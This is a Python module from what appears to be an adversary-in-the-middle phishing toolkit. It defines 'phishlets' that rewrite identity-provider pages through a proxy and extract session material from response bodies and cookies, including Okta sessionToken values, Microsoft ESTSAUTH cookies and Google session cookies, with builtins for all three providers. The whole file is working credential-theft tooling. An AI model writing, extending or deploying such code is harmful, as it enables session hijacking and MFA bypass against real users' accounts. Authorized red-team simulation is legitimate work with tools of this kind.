"""AiTM phishlets: per-IdP body sub-filters and token extractors.

A phishlet (JSON) declares regex substitutions applied to upstream bodies
after the generic host rewrite, and extractors that pull session material
out of response bodies/Set-Cookie headers (Okta ``sessionToken`` JSON,
Microsoft ESTSAUTH cookies, Google session cookies...). Replacement strings
support ``{pub_origin}``, ``{pub_host}``, ``{up_origin}``, ``{up_host}`` and
``{pub_origin_escaped}`` (JSON-escaped ``https:\\/\\/host`` form).
"""
from __future__ import annotations

import fnmatch
import json
import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

BUILTIN_DIR = Path(__file__).with_name("builtins")


@dataclass
class SubFilter:
    pattern: re.Pattern[str]
    replacement: str
    hosts: list[str] = field(default_factory=list)

    def host_ok(self, up_host: str) -> bool:
        return not self.hosts or any(fnmatch.fnmatch(up_host, h) for h in self.hosts)


@dataclass
class Extractor:
    name: str
    source: str            # body | cookie | set-cookie
    pattern: re.Pattern[str]
    hosts: list[str] = field(default_factory=list)

    def host_ok(self, up_host: str) -> bool:
        return not self.hosts or any(fnmatch.fnmatch(up_host, h) for h in self.hosts)


class Phishlet:
    def __init__(self, data: dict[str, Any]) -> None:
        self.name = str(data.get("name") or "custom")
        self.sub_filters = [
            SubFilter(re.compile(str(f["pattern"])), str(f.get("replacement", "")),
                      [str(h).lower() for h in f.get("hosts") or []])
            for f in data.get("sub_filters") or []
        ]
        self.extractors = [
            Extractor(str(e["name"]), str(e.get("source") or "body").lower(),
                      re.compile(str(e["pattern"])),
                      [str(h).lower() for h in e.get("hosts") or []])
            for e in data.get("extractors") or []
        ]

    @classmethod
    def from_dict(cls, data: dict[str, Any]) -> "Phishlet":
        return cls(data)

    def apply_text(self, text: str, up_host: str, variables: dict[str, str]) -> str:
        out = text
        for f in self.sub_filters:
            if not f.host_ok(up_host):
                continue
            repl = f.replacement
            for key, val in variables.items():
                repl = repl.replace("{" + key + "}", val)
            out = f.pattern.sub(repl, out)
        return out

    def extract(self, *, body: bytes, set_cookie_text: str, cookie_text: str,
                up_host: str) -> dict[str, str]:
        found: dict[str, str] = {}
        body_text = body.decode("utf-8", errors="replace") if body else ""
        for ex in self.extractors:
            if not ex.host_ok(up_host):
                continue
            haystack = {"body": body_text, "cookie": cookie_text,
                        "set-cookie": set_cookie_text}.get(ex.source, "")
            if not haystack:
                continue
            for m in ex.pattern.finditer(haystack):
                value = ""
                if m.groups():
                    # Prefer the last non-empty group (name, value) captures.
                    for g in reversed(m.groups()):
                        if g:
                            value = g
                            break
                else:
                    value = m.group(0)
                if value:
                    found[ex.name] = value
                    break
        return found


def load_phishlet(spec: str) -> Phishlet:
    p = Path(spec)
    if not p.exists():
        name = spec if spec.endswith(".json") else f"{spec}.json"
        candidate = BUILTIN_DIR / name
        if candidate.exists():
            p = candidate
        else:
            raise SystemExit(f"phishlet not found: {spec!r} (builtins: microsoft, okta, google)")
    return Phishlet(json.loads(p.read_text(encoding="utf-8")))
